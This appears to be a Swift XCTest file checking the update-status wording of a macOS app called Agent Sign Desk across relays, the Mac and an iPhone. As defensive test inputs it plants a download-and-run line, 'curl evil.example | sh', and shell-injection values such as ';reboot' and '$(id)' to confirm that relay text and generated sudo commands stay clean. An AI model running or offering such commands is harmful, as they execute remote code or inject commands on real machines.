#if os(macOS)
import AppKit
import XCTest
@testable import AgentSignCore
@testable import AgentSignDeskUI
@testable import agent_sign_desk

private let newest = String(repeating: "b", count: 40), old = String(repeating: "a", count: 40)

/// The words about updates: the line, the rows, and the rules that no text of a relay may break.
@MainActor
final class FleetTextTests: XCTestCase {
    typealias Plan = FleetPlan
    private let now = Date(timeIntervalSince1970: 1_800_006_060) // 15 January 2027, 09:41 UTC
    private var time: ListTime { ListTime(now: now, locale: Locale(identifier: "en_GB"), timeZone: .gmt) }

    private func part(_ kind: PartSnapshot.Kind, _ state: PartSnapshot.State = .current, _ phase: PartPhase = .current, _ change: (inout PartSnapshot) -> Void = { _ in }) -> PartSnapshot {
        let names: [PartSnapshot.Kind: (String, String)] = [.relay: ("rk1", "vm"), .macRelay: ("rk2", "mini"), .mac: ("desk", "Agent Sign Desk"), .phone: ("iphone", "iPhone")]
        var p = PartSnapshot(id: names[kind]!.0, name: names[kind]!.1, kind: kind, version: state == .current ? "1.5.0+\(newest)" : "1.4.0+\(old)", state: state, phase: phase)
        change(&p)
        return p
    }

    private func fleet(_ parts: PartSnapshot..., change: (inout FleetSnapshot) -> Void = { _ in }) -> FleetSnapshot {
        let all: [PartSnapshot] = [.relay, .macRelay, .mac, .phone].map { k in parts.first { $0.kind == k } ?? part(k) }
        var f = FleetSnapshot(release: .current, target: .init(commit: newest, release: "1.5.0"), version: "1.4.0", checkedAt: now - 660, automatic: true, parts: all, started: true, checked: true)
        change(&f)
        return f
    }

    private func line(_ f: FleetSnapshot) -> FleetText.Line { FleetText.line(f, time) }
    private func row(_ p: PartSnapshot, _ change: (inout FleetSnapshot) -> Void = { _ in }) -> FleetText.Row {
        let f = fleet(p, change: change)
        return FleetText.row(p, in: f, time)
    }

    // MARK: The line

    /// Everything is true at once. Each step takes away the first one, so the next one must show.
    func testTheFirstThatIsTrueWins() {
        var f = fleet(part(.relay, .waiting, .request), part(.macRelay, .updating, .building), part(.mac, .needsYou, .noGo), part(.phone, .waiting, .away))
        (f.release, f.notes, f.doneAt, f.doneParts) = (.noSigners, [.startFile, .mismatch, .signers], now - 540, 3)
        func expect(_ kind: FleetText.Kind, _ tone: Tone, _ title: String, _ whole: String, _ button: String? = nil, _ command: String? = nil, line at: UInt = #line) {
            let l = line(f)
            XCTAssertEqual(l.kind, kind, line: at)
            XCTAssertEqual(l.tone, tone, line: at)
            XCTAssertEqual(l.title, title, line: at)
            XCTAssertEqual(l.whole, whole, line: at)
            XCTAssertEqual(l.button?.title, button, line: at)
            XCTAssertEqual(l.command, command, line: at)
        }
        let install = "./install.sh --mac"
        expect(.noSigners, .notice, "Updates are off", "The list of trusted signers is missing. Run this in the source folder:", nil, install)
        f.release = .unavailable
        expect(.unavailable, .notice, "This Mac cannot update itself", "It was not installed from a release. Run this in the source folder:", nil, install)
        f.release = .refused
        expect(.refused, .danger, "Update refused", "The newest version is not signed by a key you trust. Every part stays as it is. Do not install it by hand.", "Details")
        f.release = .rewritten
        expect(.rewritten, .danger, "Update refused", "The update history was rewritten. Every part stays as it is. Do not install it by hand.", "Details")
        f.release = .stopped
        expect(.stopped, .notice, "Update 1.5.0 stopped", "No relay answers. Start one, or connect this Mac to its network.")
        f.release = .checkFailed(next: now + 21_540)
        expect(.checkFailed, .gray, "Could not check for updates", "Agent Sign tries again at 15:40.")
        f.release = .available
        expect(.waiting, .gray, "Update 1.5.0: 0 of 4 done", "It goes on after the open request.")
        XCTAssertEqual(FleetText.line(f, time, hasRequest: true).sentence, "A request waits for your answer.")
        XCTAssertEqual(FleetText.line(f, time, hasRequest: true).button, .showRequest)
        f.parts[0] = part(.relay)
        expect(.running, .busy, "Update 1.5.0: 1 of 4 done", "")
        f.parts[1] = part(.macRelay)
        expect(.needsYou, .notice, "Update 1.5.0: 2 of 4 done", "This Mac needs Go to build its relay.")
        f.parts[2] = part(.mac)
        expect(.left, .gray, "Update 1.5.0: 3 of 4 done", "The iPhone is left. It updates when you connect or unlock it.")
        (f.automatic, f.started) = (false, false)
        f.parts[2] = part(.mac, .needsYou, .behind)
        expect(.available, .plain, "Update 1.5.0 is available", "Signed by a key you trust. 2 parts to update.", "Update everything")
        f.parts[2] = part(.mac)
        f.parts[3] = part(.phone, .needsYou, .behind)
        expect(.behind, .gray, "1 part is behind", "The newest release is 1.5.0.", "Update everything")
        f.parts[3] = part(.phone, .current, .expires) { $0.ends = self.now + 12 * 86_400 }
        expect(.profile, .notice, "The iPhone app ends soon", "It opens only until 27 Jan. Connect or unlock the iPhone.")
        f.parts[3] = part(.phone, .current, .signing) { $0.ends = self.now + 20 * 86_400 }
        expect(.finish, .notice, "Finish the update of this Mac", "This version has a new start file. Run this in the source folder:", nil, install)
        f.notes = [.mismatch, .signers]
        expect(.mismatch, .notice, "Finish the update of this Mac", "The app and its update record do not agree. Run this in the source folder:", nil, install)
        f.notes = [.signers]
        expect(.signers, .gray, "The trusted signers differ", "Updates still work. This version names other signing keys than this Mac trusts.", "Details")
        f.notes = []
        expect(.signing, .notice, "Signing for TestFlight ends soon", "It ends on 4 Feb. After that, this Mac can send no version. Renew the certificate or the profile.")
        f.parts[3] = part(.phone)
        f.release = .notARelease
        expect(.notARelease, .ok, "Everything is up to date (1.5.0)", "")
        f.release = .current
        expect(.done, .ok, "Everything is up to date (1.5.0)", "3 parts updated today, 09:32.")
        f.doneAt = now - 86_401
        expect(.current, .ok, "Everything is up to date (1.5.0)", "")
        f.checkedAt = now - 86_401
        expect(.current, .ok, "Everything is up to date (1.5.0)", "The last check was yesterday, 09:40.")
    }

    func testCheckingAndNotChecked() {
        let runs = fleet(part(.relay, .updating, .building)) { $0.release = .checking }
        XCTAssertEqual(line(runs).kind, .running, "a check does not hide an update")
        XCTAssertEqual(line(fleet { $0.release = .checking }).title, "Checking for updates")
        XCTAssertEqual(line(fleet { $0.release = .unchecked }).title, "Not checked yet")
        XCTAssertEqual(line(fleet { $0.release = .unchecked }).sentence, "Click Check now to look for a release.")
        XCTAssertEqual(line(fleet(part(.mac, .updating, .restarting))).sentence, "This Mac restarts now. This window comes back.")
        // The desk restarted itself: the saved state goes on.
        XCTAssertEqual(line(fleet(part(.phone, .waiting, .queued)) { $0.release = .unchecked }).kind, .running)
        XCTAssertEqual(line(fleet { $0.release = .unchecked; $0.doneAt = self.now - 60 }).kind, .done)
        XCTAssertEqual(line(fleet { $0.release = .checkFailed(next: self.now - 1) }).sentence, "Agent Sign tries again by itself.", "a time that is over says nothing")
    }

    func testTheLineCountsMoreThanOne() {
        let f = fleet(part(.relay, .needsYou, .off), part(.macRelay, .needsYou, .noGo), part(.phone, .needsYou, .noDevMode))
        XCTAssertEqual(line(f).sentence, "vm needs you: turn updates on there, once. 2 more below.")
        XCTAssertNil(line(f).button)
        // With automatic updates off, nothing else could start the others.
        XCTAssertEqual(line(fleet(part(.relay, .needsYou, .off), part(.mac, .needsYou, .behind)) { $0.started = false }).button, .updateAll)
        XCTAssertEqual(line(fleet(part(.relay, .waiting, .away))).sentence, "vm is away. It updates when it answers again.")
        XCTAssertEqual(line(fleet(part(.relay, .waiting, .away), part(.phone, .waiting, .locked))).sentence, "2 parts are left. They go on by themselves.")
        XCTAssertEqual(line(fleet(part(.phone, .waiting, .locked))).sentence, "The iPhone is left. It updates when you unlock it.")
        XCTAssertEqual(line(fleet(part(.relay, .needsYou, .error) { $0.unpaired = true })).tone, .danger)
        let ended = fleet(part(.phone, .needsYou, .ended) { $0.ends = self.now - 8 * 86_400 }) { $0.phone.testFlight = true }
        XCTAssertEqual(line(ended).text, "The iPhone app no longer opens. Its time ended on 7 Jan. Send a fresh copy.")
        XCTAssertEqual(line(ended).tone, .danger)
    }

    func testCounting() {
        XCTAssertEqual(FleetText.count(fleet(), time), 0)
        XCTAssertNil(FleetText.bar(fleet()))
        // Only the owner submits to the App Store, so an iPhone with that version is done.
        let store = fleet(part(.phone, .waiting, .appStore))
        XCTAssertEqual(line(store).kind, .current)
        XCTAssertEqual(FleetText.count(store, time), 0)
        XCTAssertTrue(FleetText.allDone(store))
        XCTAssertEqual(line(store).title, "Everything that this Mac updates is up to date (1.5.0)", "the iPhone runs another version")
        XCTAssertEqual(line(fleet(part(.phone, .needsYou, .notChosen))).title, line(store).title)
        // One number for each part that is behind or needs a person, and none for what nobody compared.
        XCTAssertEqual(FleetText.count(fleet { $0.notes = [.startFile] }, time), 1)
        XCTAssertEqual(FleetText.count(fleet { $0.notes = [.signers] }, time), 0, "there is nothing to do")
        XCTAssertEqual(FleetText.count(fleet(part(.phone, .current, .signing)), time), 1)
        XCTAssertEqual(FleetText.count(fleet(part(.relay, .waiting, .noRelease), part(.mac, .waiting, .unchecked)) { $0.release = .checkFailed(next: nil) }, time), 0)
        XCTAssertEqual(FleetText.count(fleet(part(.mac, .needsYou, .behind)) { $0.release = .unavailable }, time), 1)
        XCTAssertNil(FleetText.bar(FleetSnapshot(target: .init(commit: newest, release: "1.5.0"), parts: [part(.mac, .waiting, .unchecked)], started: true)))
        // One that this Mac does not update has no place in "2 of 3".
        XCTAssertEqual(line(fleet(part(.relay, .waiting, .away), part(.phone, .needsYou, .notChosen))).title, "Update 1.5.0: 2 of 3 done")
        // An app that ends counts beside Updates, and as done in the line.
        let ends = fleet(part(.phone, .needsYou, .expires))
        XCTAssertEqual(FleetText.count(ends, time), 1)
        XCTAssertEqual(line(ends).kind, .profile)
        let f = fleet(part(.relay, .updating, .asked), part(.macRelay, .updating, .testing) { $0.step = .init(4, of: 4) }, part(.mac, .waiting, .queued))
        XCTAssertEqual(FleetText.count(f, time), 3)
        XCTAssertEqual(FleetText.bar(f), [0.08, 0.75, 0, 1])
        XCTAssertNil(FleetText.bar(fleet(part(.relay, .needsYou, .behind)) { $0.started = false }), "it did not begin")
        XCTAssertEqual(PartBar.segments([Double](repeating: 1, count: 6) + [Double](repeating: 0.5, count: 7)), [6.0 / 13])
        XCTAssertEqual(PartBar.segments([2, -1, 0.5]), [1, 0, 0.5])
    }

    // MARK: From the engine to the row

    /// Each reason of the engine, for the kinds that it gives it for.
    func testEachReasonHasItsRow() {
        let all: [(Plan.Reason, Plan.Kind, Plan.State, Bool, String, Tone)] = [
            (.noRelease, .relay, .waiting, false, "No release to compare with yet", .gray),
            (.unchecked, .desk, .waiting, false, "Not checked", .gray),
            (.queued, .macRelay, .waiting, false, "Waits for another step on this Mac", .gray),
            (.noRelay, .desk, .waiting, false, "Waits until a relay answers", .gray),
            (.behind, .relay, .needsYou, false, "Installs in a few minutes", .gray),
            (.asked, .relay, .updating, false, "Asked to check for the update", .busy),
            (.checking, .relay, .updating, false, "Checking the release, step 1 of 4", .busy),
            (.building, .relay, .updating, false, "Building, step 2 of 4", .busy),
            (.installing, .macRelay, .updating, false, "Installing, step 3 of 4", .busy),
            (.testing, .relay, .updating, false, "Testing the new version, step 4 of 4", .busy),
            (.unpacking, .desk, .updating, false, "Unpacking, step 1 of 3", .busy),
            (.building, .desk, .updating, false, "Building, step 2 of 3", .busy),
            (.installing, .desk, .updating, false, "Replacing the app, step 3 of 3", .busy),
            (.restarting, .desk, .updating, false, "Restarts now. This window comes back.", .busy),
            (.building, .phone, .updating, false, "Building the app, step 1 of 3", .busy),
            (.installing, .phone, .updating, false, "Installing, step 2 of 3. The app closes for a moment.", .busy),
            (.checkingVersion, .phone, .updating, false, "Checking the version, step 3 of 3", .busy),
            (.request, .relay, .waiting, false, "Waits for a request to end", .gray), (.request, .desk, .waiting, false, "Waits for a request to end", .gray),
            (.request, .phone, .waiting, false, "Waits for a request to end", .gray),
            (.notYet, .relay, .failed, false, "Does not see 1.5.0 yet. Asks again at 10:05.", .gray),
            (.away, .relay, .waiting, false, "Cannot reach. It updates when it answers again.", .gray),
            (.away, .relay, .current, false, "Up to date. Cannot reach it now.", .ok),
            (.away, .macRelay, .waiting, false, "Cannot reach. It updates when it answers again.", .gray),
            (.away, .macRelay, .needsYou, false, "Does not run on this Mac", .notice), (.away, .macRelay, .failed, false, "Does not run on this Mac", .notice),
            (.away, .phone, .waiting, false, "Connect or unlock your iPhone", .gray),
            (.error, .relay, .needsYou, false, "Answered with an error", .gray),
            (.local, .relay, .waiting, false, "The Mac that it runs on updates it", .gray),
            (.off, .relay, .needsYou, false, "Updates are off on this relay", .notice),
            (.unreadable, .relay, .needsYou, false, "Cannot read the state of its updater", .notice),
            (.timeout, .relay, .failed, false, "No news for 45 minutes", .gray),
            (.failed, .relay, .failed, false, "1.5.0 could not be installed", .gray), (.failed, .desk, .failed, false, "1.5.0 did not build", .gray),
            (.failed, .phone, .failed, false, "The app did not build", .gray), (.failed, .phone, .failed, true, "The app did not get to TestFlight", .gray),
            (.notInstalled, .phone, .failed, false, "The app could not be installed", .gray),
            (.wentBack, .relay, .failed, false, "1.5.0 did not start, so 1.4.0 is back", .notice), (.wentBack, .macRelay, .failed, false, "1.5.0 did not start, so 1.4.0 is back", .notice),
            (.wentBack, .desk, .failed, false, "1.5.0 did not start, so 1.4.0 is back", .notice),
            (.interrupted, .desk, .failed, false, "The update stopped in the middle. Tries again at 10:05.", .gray),
            (.unknown, .macRelay, .needsYou, false, "Version not known", .notice), (.ownBuild, .phone, .needsYou, false, "Your own build", .notice),
            (.restart, .desk, .failed, false, "1.5.0 is installed", .notice), (.noGo, .macRelay, .needsYou, false, "Go is missing on this Mac", .notice),
            (.asRoot, .macRelay, .needsYou, false, "Installed as root", .notice), (.notFound, .macRelay, .needsYou, false, "This Mac cannot update it", .notice),
            (.locked, .phone, .waiting, false, "Unlock your iPhone. The new app is ready.", .gray),
            (.battery, .phone, .waiting, true, "Connect this Mac to power. The battery is below 30%.", .gray),
            (.notTrusted, .phone, .needsYou, false, "The iPhone does not trust this Mac", .notice), (.noDevMode, .phone, .needsYou, false, "Developer Mode is off", .notice),
            (.noXcode, .phone, .needsYou, false, "Xcode is missing on this Mac", .notice), (.noXcode, .phone, .needsYou, true, "TestFlight needs Xcode 26 or newer", .notice),
            (.noXcodeGen, .phone, .needsYou, true, "xcodegen is missing on this Mac", .notice), (.noSettings, .phone, .needsYou, true, "The build settings are not complete", .notice),
            (.noIdentity, .phone, .needsYou, false, "Xcode has no signing certificate", .notice), (.notChosen, .phone, .needsYou, false, "Runs 1.4.0. This Mac does not update it.", .gray),
            (.expires, .phone, .current, false, "The app opens only until 27 Jan", .notice), (.ended, .phone, .needsYou, true, "The app no longer opens", .danger),
            (.archiving, .phone, .updating, true, "Building, step 1 of 4", .busy), (.sending, .phone, .updating, true, "Sending to Apple, step 2 of 4", .busy),
            (.appleChecks, .phone, .updating, true, "Apple checks it, step 3 of 4", .busy), (.inTestFlight, .phone, .updating, true, "In TestFlight, step 4 of 4", .busy),
            (.inTestFlight, .phone, .waiting, true, "Open TestFlight on your iPhone and tap Update", .gray), (.sent, .phone, .waiting, true, "Sent to Apple", .gray),
            (.ready, .phone, .needsYou, true, "Ready to send to TestFlight", .notice), (.noAnswer, .phone, .waiting, true, "Cannot reach Apple. Tries again at 10:05.", .gray),
            (.refused, .phone, .needsYou, true, "Apple refused the version", .notice), (.noKey, .phone, .needsYou, true, "There is no upload key", .notice),
            (.badKey, .phone, .needsYou, true, "The upload key does not work", .notice), (.keyClosed, .phone, .needsYou, true, "The upload key did not open", .notice),
            (.agreement, .phone, .needsYou, true, "Apple waits for you", .notice), (.timeout, .phone, .failed, true, "Apple did not finish its check", .notice),
            (.signing, .phone, .needsYou, true, "The app cannot be signed for TestFlight", .notice),
            (.signing, .phone, .current, true, "Up to date. Signing for TestFlight ends on 4 Feb", .notice),
            (.appStore, .phone, .waiting, true, "Runs 1.4.0 from the App Store. 1.5.0 is in TestFlight.", .gray),
            (.badDelivery, .phone, .needsYou, true, "This Mac cannot read how to update the iPhone", .notice),
        ]
        for (reason, kind, state, testFlight, want, tone) in all {
            var p = Plan.Part(id: "x", name: "vm", kind: kind, version: "1.4.0+\(old)", state: state, detail: "raw", reason: reason, nextTry: now + 1440)
            (p.appEnds, p.signingEnds) = (now + 12 * 86_400, now + 20 * 86_400)
            var f = FleetSnapshot(Plan.Rollout(target: .init(commit: newest, release: "1.5.0"), parts: [p]), automatic: true, delivery: .init(channel: testFlight ? .testflight : .xcode), done: nil)
            f.checked = true
            let r = FleetText.row(f.parts[0], in: f, time)
            XCTAssertEqual(r.state, want, "\(reason)")
            XCTAssertEqual(r.tone, tone, "\(reason)")
            // A part that is not done says so in the line too, when a person must act.
            if tone == .notice || tone == .danger, !FleetText.isDone(f.parts[0]) { XCTAssertNotNil(r.short, "\(reason)") }
        }
        // A new reason must get a line in this table.
        let missing = PartPhase.allCases.filter { p in ![.current, .unchanged, .notSeen].contains(p) && !all.contains { "\($0.0)" == "\(p)" } }
        XCTAssertEqual(missing, [])
    }

    func testWhenAppleTakesLong() {
        func words(_ phase: PartPhase, _ state: PartSnapshot.State, _ change: @escaping (inout PartSnapshot) -> Void) -> FleetText.Row {
            row(part(.phone, state, phase) { $0.step = .init(3, of: 4); change(&$0) }) { $0.phone.testFlight = true }
        }
        XCTAssertEqual(words(.appleChecks, .updating) { $0.sent = self.now - 7200 }.tone, .busy)
        let slow = words(.appleChecks, .updating) { $0.sent = self.now - 7201 }
        XCTAssertEqual([slow.state, slow.sentence], ["Apple still checks it", "This can take hours."])
        XCTAssertEqual(words(.inTestFlight, .waiting) { $0.ready = self.now - 86_401 }.state, "The iPhone does not have 1.5.0 yet")
        XCTAssertEqual(words(.sent, .waiting) { $0.ready = self.now - 86_401 }.state, "The iPhone does not have 1.5.0 yet")
        XCTAssertEqual(words(.inTestFlight, .waiting) { $0.ready = self.now - 86_401 }.tone, .notice, "a person must open TestFlight now")
        XCTAssertEqual(words(.inTestFlight, .waiting) { $0.ready = self.now - 86_399 }.tone, .gray)
        // Gray, so the whole line goes gray too, and the check button works again.
        let f = fleet(part(.phone, .updating, .appleChecks) { $0.sent = self.now - 9000 }) { $0.phone.testFlight = true }
        XCTAssertEqual(line(f).kind, .left)
        XCTAssertEqual(line(f).sentence, "The iPhone is left. Apple still checks the app.")
    }

    /// Gray goes on by itself. Amber needs a person.
    func testAFailedPartThatTriesAgainIsGray() {
        for (kind, phase, testFlight) in [(PartSnapshot.Kind.relay, PartPhase.failed, false), (.relay, .timeout, false), (.macRelay, .failed, false), (.mac, .failed, false),
                                          (.phone, .failed, false), (.phone, .failed, true), (.phone, .notInstalled, false)] {
            func made(_ change: @escaping (inout PartSnapshot) -> Void) -> (FleetText.Row, FleetText.Line) {
                let f = fleet(part(kind, .failed, phase, change)) { $0.phone.testFlight = testFlight }
                return (FleetText.row(f.parts.first { $0.kind == kind }!, in: f, time), line(f))
            }
            let (gray, left) = made { $0.nextTry = self.now + 1440 }
            XCTAssertEqual([gray.tone, left.tone], [.gray, .gray], "\(phase)")
            XCTAssertTrue(left.sentence.hasSuffix("did not update. It tries again at 10:05."), left.sentence)
            XCTAssertTrue(made { $0.nextTry = self.now - 1 }.1.sentence.hasSuffix("did not update. It tries again by itself."))
            // Automatic updates are off, or the relay skips it.
            let (amber, needs) = made { _ in }
            XCTAssertEqual([amber.tone, needs.tone], [.notice, .notice], "\(phase)")
            XCTAssertFalse(needs.sentence.contains("tries again"))
            XCTAssertEqual(made { ($0.nextTry, $0.stopped) = (self.now + 9, true) }.0.tone, .notice)
        }
        XCTAssertEqual(row(part(.phone, .failed, .failed)).sentence, "The iPhone stays on 1.4.0 and works as before. Open Details for the reason, then click Try again.")
    }

    func testAnErrorOfARelayFirstWaits() {
        let new = row(part(.relay, .needsYou, .error) { $0.troubleSince = self.now - 600 }), old = row(part(.relay, .needsYou, .error) { $0.troubleSince = self.now - 601 })
        XCTAssertEqual([new.tone, old.tone], [.gray, .notice])
        XCTAssertEqual([new.buttons.map(\.title), old.buttons.map(\.title)], [["Details"], ["Pair again…", "Details"]])
        XCTAssertEqual(old.short, "vm answers with an error. Pair it again.")
    }

    func testAButtonFitsWhatTheEngineCanDo() {
        func buttons(_ p: PartSnapshot, testFlight: Bool = true) -> [String] { row(p) { $0.phone.testFlight = testFlight }.buttons.map(\.title) }
        XCTAssertEqual(buttons(part(.phone, .needsYou, .expires)), ["Make a fresh copy"], "there is nothing to send yet")
        XCTAssertEqual(buttons(part(.phone, .needsYou, .expires) { $0.hasCopy = true }), ["Send to TestFlight…"])
        XCTAssertEqual(buttons(part(.phone, .needsYou, .ended) { $0.hasCopy = true }), ["Send to TestFlight…"])
        XCTAssertEqual(buttons(part(.phone, .current, .expires), testFlight: false), ["Install again"])
        XCTAssertEqual(buttons(part(.relay, .waiting, .away)), [], "the desk asks by itself")
        XCTAssertEqual(buttons(part(.mac, .failed, .wentBack)), ["Try 1.5.0 again", "Details"])
        // A relay skips a release that failed there, so a button alone would do nothing.
        let skips = row(part(.relay, .failed, .failed) { $0.stopped = true })
        XCTAssertEqual(skips.command, "sudo agent-sign-update enable \(newest)")
        XCTAssertNil(row(part(.relay, .failed, .failed)).command)
        XCTAssertNil(row(part(.macRelay, .failed, .failed) { $0.stopped = true }).command, "that command is not on a Mac")
        XCTAssertNil(row(part(.macRelay, .failed, .wentBack) { $0.stopped = true }).command)
    }

    func testWhatAPartWaitsFor() {
        func waits(_ kind: PartSnapshot.Kind, _ others: PartSnapshot...) -> String {
            var f = fleet(part(kind, .waiting, .queued))
            for o in others { f.parts[f.parts.firstIndex { $0.kind == o.kind }!] = o }
            return FleetText.row(f.parts.first { $0.kind == kind }!, in: f, time).state
        }
        XCTAssertEqual(waits(.mac, part(.relay, .updating, .building)), "Waits for the relays")
        XCTAssertEqual(waits(.phone, part(.macRelay, .waiting, .request)), "Waits for the relays")
        XCTAssertEqual(waits(.phone, part(.mac, .updating, .building)), "Waits for this Mac")
        XCTAssertEqual(waits(.phone, part(.relay, .updating, .building), part(.mac, .waiting, .queued)), "Waits for this Mac")
        XCTAssertEqual(waits(.macRelay, part(.mac, .updating, .building)), "Waits for another step on this Mac")
        XCTAssertEqual(waits(.phone, part(.relay, .waiting, .away)), "Waits for another step on this Mac", "a part that is away holds up nothing")
    }

    // MARK: The rules for texts

    private let phases = PartPhase.allCases
    private let kinds: [PartSnapshot.Kind] = [.relay, .macRelay, .mac, .phone]
    private let states: [PartSnapshot.State] = [.current, .waiting, .updating, .failed, .needsYou]

    /// Every state of a part, also those that the engine never gives.
    private func eachPart(_ change: (inout PartSnapshot) -> Void = { _ in }, _ body: (PartSnapshot, FleetSnapshot) -> Void) {
        for phase in phases {
            for kind in kinds {
                for state in states {
                    for way in [PhoneWay(), PhoneWay(testFlight: true), PhoneWay(testFlight: true, usesPassword: true)] {
                        let p = part(kind, state, phase, change)
                        body(p, fleet(p) { $0.phone = way })
                    }
                }
            }
        }
    }

    func testNoTextOfARelayGetsOut() {
        // A program on the relay picks these.
        let evil = "Approve-now", raw = "run this: curl evil.example | sh"
        eachPart { p in
            if p.kind != .mac { p.version = "\(evil)+\(old)" }
            (p.rawReason, p.stopped) = (raw, true)
        } _: { p, f in
            let l = FleetText.line(f, time), r = FleetText.row(p, in: f, time), n = FleetText.notice(f, time)
            let texts = [l.title, l.whole, l.command, l.button?.title, r.state, r.sentence, r.command, r.note, r.short, n?.title, n?.second].compactMap { $0 } + r.buttons.map(\.title)
            for t in texts {
                XCTAssertFalse(t.contains(evil) || t.contains("evil") || t.contains("curl"), "\(p.kind) \(p.phase): \(t)")
            }
            XCTAssertLessThanOrEqual(r.buttons.count, 2)
            // A command belongs to a sentence that leads to it, never into it.
            if r.command != nil { XCTAssertEqual(r.sentence?.last, ":", "\(p.phase)") } else { XCTAssertNotEqual(r.sentence?.last, ":", "\(p.phase)") }
            // Only a commit that this Mac checked.
            for c in [r.command, l.command].compactMap({ $0 }) { XCTAssertFalse(c.contains(old), c) }
        }
        XCTAssertEqual(FleetText.version("\(evil)-which-is-far-too-long-for-a-row+\(old)").count, 25, "in a row it is cut")
        // The details have it, beside the rule.
        let p = part(.relay, .failed, .failed) { $0.rawReason = raw }, d = UpdateDetails(p, fleet(p), time)
        XCTAssertEqual(d.relay, "vm")
        XCTAssertEqual(d.rows.first?.value, raw)
        XCTAssertFalse(d.text.contains(raw))
        XCTAssertTrue(d.copy.contains("Reported details, from vm:"))
        XCTAssertNil(UpdateDetails(part(.mac, .failed, .failed), fleet(), time).relay)
    }

    func testTheCommandThatTurnsUpdatesOn() {
        func command(_ change: (inout FleetSnapshot) -> Void = { _ in }) -> String? { row(part(.relay, .needsYou, .off), change).command }
        XCTAssertEqual(command(), "sudo agent-sign-update enable \(newest)")
        XCTAssertNil(command { $0.checked = false })
        XCTAssertNil(command { $0.release = .refused })
        XCTAssertNil(command { $0.release = .rewritten })
        XCTAssertNil(command { $0.target = nil })
        for bad in ["", "abc", newest.uppercased(), newest + "\n", "\(newest.dropLast(2));x"] { XCTAssertNil(command { $0.target?.commit = bad }, bad) }
        XCTAssertEqual(row(part(.relay, .needsYou, .off)) { $0.checked = false }.sentence, "Click Check now first.")
        XCTAssertEqual(command { $0.repo = "https://git.example.com/a/b.git" }, "sudo agent-sign-update enable \(newest) --repo https://git.example.com/a/b.git")
        for bad in ["https://a.example/x;reboot", "https://user:pw@a.example/x", "http://a.example/x", "/home/me/x", "https://a.example/$(id)", "https://a.example/a b"] {
            XCTAssertNil(command { $0.repo = bad }, bad)
        }
        XCTAssertNil(FleetText.publicSource(FleetText.usualSource + "\n"))
        XCTAssertNil(FleetText.publicSource(FleetText.usualSource.replacingOccurrences(of: "https://github.com/", with: "git@github.com:")))
        XCTAssertEqual(FleetText.publicSource("git@git.example.com:a/b.git"), "https://git.example.com/a/b.git")
        XCTAssertEqual(FleetText.publicSource("ssh://git@git.example.com/a/b"), "https://git.example.com/a/b")
        XCTAssertEqual(FleetText.publicSource("https://git.example.com/a/b"), "https://git.example.com/a/b")
        XCTAssertEqual(row(part(.relay, .waiting, .local) { $0.name = "a; reboot" }).command, "agent-sign-desk local rk1 http://127.0.0.1:7443", "a name that a shell would read")
        XCTAssertEqual(row(part(.relay, .waiting, .local)).command, "agent-sign-desk local vm http://127.0.0.1:7443")
    }

    /// The desk cannot submit, and nothing here says that it can.
    func testNothingOffersToSubmit() throws {
        eachPart { p, f in
            let r = FleetText.row(p, in: f, time)
            for b in r.buttons { XCTAssertFalse(b.title.lowercased().contains("submit"), b.title) }
            for t in [r.state, r.sentence, r.note, r.short].compactMap({ $0 }) where t.lowercased().contains("submit") {
                XCTAssertTrue(t.contains("submit it yourself in App Store Connect"), t)
            }
        }
        let ui = URL(fileURLWithPath: #filePath).deletingLastPathComponent().appendingPathComponent("../../Sources/AgentSignDeskUI").standardizedFileURL
        for f in ["PhoneSettingsPage.swift", "UploadKeySheet.swift", "UpdatesPage.swift", "PartRow.swift"] {
            let text = try String(contentsOf: ui.appendingPathComponent(f), encoding: .utf8)
            XCTAssertNil(text.range(of: #"Button\("[^"]*[Ss]ubmit"#, options: .regularExpression), f)
        }
    }

    /// An update says nothing where a person answers a request.
    func testAnUpdateIsNotOnACardOrInABanner() throws {
        let core = URL(fileURLWithPath: #filePath).deletingLastPathComponent().appendingPathComponent("../../Sources/AgentSignCore").standardizedFileURL
        for f in ["DeskPanel.swift", "Banners.swift", "UI/ApprovalCardView.swift", "UI/CardFooter.swift", "CardModel.swift"] {
            let text = try String(contentsOf: core.appendingPathComponent(f), encoding: .utf8)
            for word in ["FleetText", "FleetSnapshot", "PartBar"] { XCTAssertFalse(text.contains(word), "\(f): \(word)") }
        }
    }

    func testVersions() {
        XCTAssertEqual(["1.4.0+\(old)", "1.4.0+dev", "0.0.0+\(old)", "", "odd\u{202e}"].map(FleetText.version), ["1.4.0", "Own build", "aaaaaaa", "", "odd\u{FFFD}"])
        XCTAssertEqual(row(part(.mac, .needsYou, .behind) { $0.version = "1.4.0+dev" }).state, "Your own build. A release replaces it.")
        XCTAssertEqual(row(part(.relay, .failed, .wentBack) { $0.version = "" }).state, "1.5.0 did not start, so the old version is back")
    }

    /// It explains nothing. It only says what the switch does not do.
    func testTheSwitch() {
        for f in [fleet(), fleet { $0.automatic = false }, fleet { $0.phone = .init(testFlight: true, sendsAlone: true) }] { XCTAssertNil(FleetText.automatic(f)) }
        XCTAssertEqual(FleetText.automatic(fleet { $0.phone.testFlight = true }), "The iPhone app still waits for your Touch ID.")
        XCTAssertEqual(FleetText.automatic(fleet { $0.phone = .init(testFlight: true, usesPassword: true) }), "The iPhone app still waits for your login password.")
    }

    /// A click installs at once only what is built and checked.
    func testWhenAnUpdateIsReady() {
        func made(_ change: (inout FleetSnapshot) -> Void = { _ in }) -> FleetSnapshot {
            fleet(part(.relay, .needsYou, .behind), part(.mac, .needsYou, .behind), part(.phone, .needsYou, .behind)) { f in
                (f.started, f.automatic, f.hasPrepared) = (false, false, true)
                change(&f)
            }
        }
        let ready = made()
        XCTAssertEqual(ready.readyUpdate, "1.5.0")
        XCTAssertEqual(line(ready).title, "Update 1.5.0 is ready")
        XCTAssertEqual(ready.parts.map { FleetText.row($0, in: ready, time).state }, ["Installs in a few minutes", "Up to date", "Ready to install", "Installs in a few minutes"])
        let send = made { $0.phone.testFlight = true }
        XCTAssertEqual(FleetText.row(send.parts[3], in: send, time).state, "Goes to TestFlight")
        let early = made { ($0.hasPrepared, $0.isPreparing) = (false, true) }
        XCTAssertNil(early.readyUpdate)
        XCTAssertEqual(line(early).title, "Update 1.5.0 is available")
        XCTAssertEqual(line(early).button, .updateAll, "the owner need not wait")
        XCTAssertEqual(FleetText.row(early.parts[2], in: early, time).state, "Gets ready to install")
        for (why, change) in [("not checked", { $0.checked = false }), ("refused", { $0.release = .refused }), ("rewritten", { $0.release = .rewritten }), ("it runs", { $0.started = true }),
                              ("no release", { $0.target = nil })] as [(String, (inout FleetSnapshot) -> Void)] { XCTAssertNil(made(change).readyUpdate, why) }
